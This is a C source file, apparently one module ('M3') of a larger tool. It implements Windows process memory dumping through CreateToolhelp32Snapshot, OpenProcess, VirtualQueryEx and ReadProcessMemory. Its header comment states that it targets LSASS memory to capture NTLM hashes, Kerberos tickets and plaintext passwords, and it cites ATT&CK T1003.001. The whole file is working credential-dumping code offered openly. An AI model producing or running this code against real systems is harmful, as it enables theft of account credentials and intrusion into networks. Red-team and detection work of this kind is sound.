/*
 * memdump.c — Process Memory Dump Implementation (M3)
 *
 * Uses only Win32 APIs:
 *   - CreateToolhelp32Snapshot / Process32First/Next (find PID)
 *   - OpenProcess (get handle)
 *   - VirtualQueryEx (enumerate memory regions)
 *   - ReadProcessMemory (read committed pages)
 *
 * Only reads regions that are:
 *   - MEM_COMMIT (backed by physical memory or pagefile)
 *   - MEM_PRIVATE (not shared with other processes)
 *   - PAGE_READABLE (PAGE_READONLY, PAGE_READWRITE, PAGE_WRITECOPY, PAGE_EXECUTE_READ)
 *
 * This targets the same memory that contains NTLM hashes, Kerberos
 * tickets, and plaintext passwords cached by LSASS.
 *
 * ATT&CK: T1003.001 (OS Credential Dumping: LSASS Memory)
 * Resources: Microsoft Docs — ReadProcessMemory, VirtualQueryEx
 */

#include "memdump.h"
#include <tlhelp32.h>
#include <stdio.h>
#include <string.h>

/* ── Find PID by process name ──────────────────────────────────────── */

DWORD memdump_find_pid(const char *process_name)
{
    DWORD pid = 0;
    HANDLE snapshot = CreateToolhelp32Snapshot(TH32CS_SNAPPROCESS, 0);
    if (snapshot == INVALID_HANDLE_VALUE)
        return 0;

    PROCESSENTRY32 pe;
    pe.dwSize = sizeof(pe);

    if (Process32First(snapshot, &pe)) {
        do {
            if (_stricmp(pe.szExeFile, process_name) == 0) {
                pid = pe.th32ProcessID;
                break;
            }
        } while (Process32Next(snapshot, &pe));
    }

    CloseHandle(snapshot);
    return pid;
}

/* ── Check if a protection value is readable ───────────────────────── */

static int is_readable(DWORD protect)
{
    switch (protect) {
        case PAGE_READONLY:
        case PAGE_READWRITE:
        case PAGE_WRITECOPY:
        case PAGE_EXECUTE_READ:
        case PAGE_EXECUTE_READWRITE:
        case PAGE_EXECUTE_WRITECOPY:
            return 1;
        default:
            return 0;
    }
}

/* ── Dump by PID ───────────────────────────────────────────────────── */

int memdump_pid(DWORD pid,
                unsigned char *out_buf, size_t *out_size,
                size_t max_size)
{
    *out_size = 0;

    /* Open the target process with read access to memory */
    HANDLE hProcess = OpenProcess(
        PROCESS_VM_READ | PROCESS_QUERY_INFORMATION,
        FALSE,
        pid);

    if (!hProcess) {
        fprintf(stderr, "[memdump] OpenProcess(%lu) failed: %lu\n",
                pid, GetLastError());
        return -1;
    }

    /* Enumerate memory regions */
    MEMORY_BASIC_INFORMATION mbi;
    unsigned char *address = (unsigned char *)0;
    size_t total = 0;
    int regions_read = 0;

    while (VirtualQueryEx(hProcess, address, &mbi, sizeof(mbi)) == sizeof(mbi)) {
        /* Advance to next region */
        unsigned char *next = (unsigned char *)mbi.BaseAddress + mbi.RegionSize;
        if (next <= address) break;  /* Prevent infinite loop */
        address = next;

        /* Filter: committed, private, readable */
        if (mbi.State != MEM_COMMIT)
            continue;
        if (mbi.Type != MEM_PRIVATE)
            continue;
        if (!is_readable(mbi.Protect))
            continue;

        /* Skip regions larger than remaining budget */
        size_t region_size = mbi.RegionSize;
        if (total + region_size > max_size) {
            region_size = max_size - total;
        }
        if (region_size == 0)
            break;

        /* Read the region */
        SIZE_T bytes_read = 0;
        if (ReadProcessMemory(hProcess, mbi.BaseAddress,
                              out_buf + total, region_size,
                              &bytes_read)) {
            total += (size_t)bytes_read;
            regions_read++;
        }

        if (total >= max_size)
            break;
    }

    CloseHandle(hProcess);
    *out_size = total;

    printf("[memdump] PID %lu: %d regions, %zu bytes dumped\n",
           pid, regions_read, total);

    return (total > 0) ? 0 : -1;
}

/* ── Dump by process name ──────────────────────────────────────────── */

int memdump_process(const char *process_name,
                    unsigned char *out_buf, size_t *out_size,
                    size_t max_size)
{
    DWORD pid = memdump_find_pid(process_name);
    if (pid == 0) {
        fprintf(stderr, "[memdump] process '%s' not found\n", process_name);
        return -1;
    }

    printf("[memdump] found %s (PID %lu)\n", process_name, pid);
    return memdump_pid(pid, out_buf, out_size, max_size);
}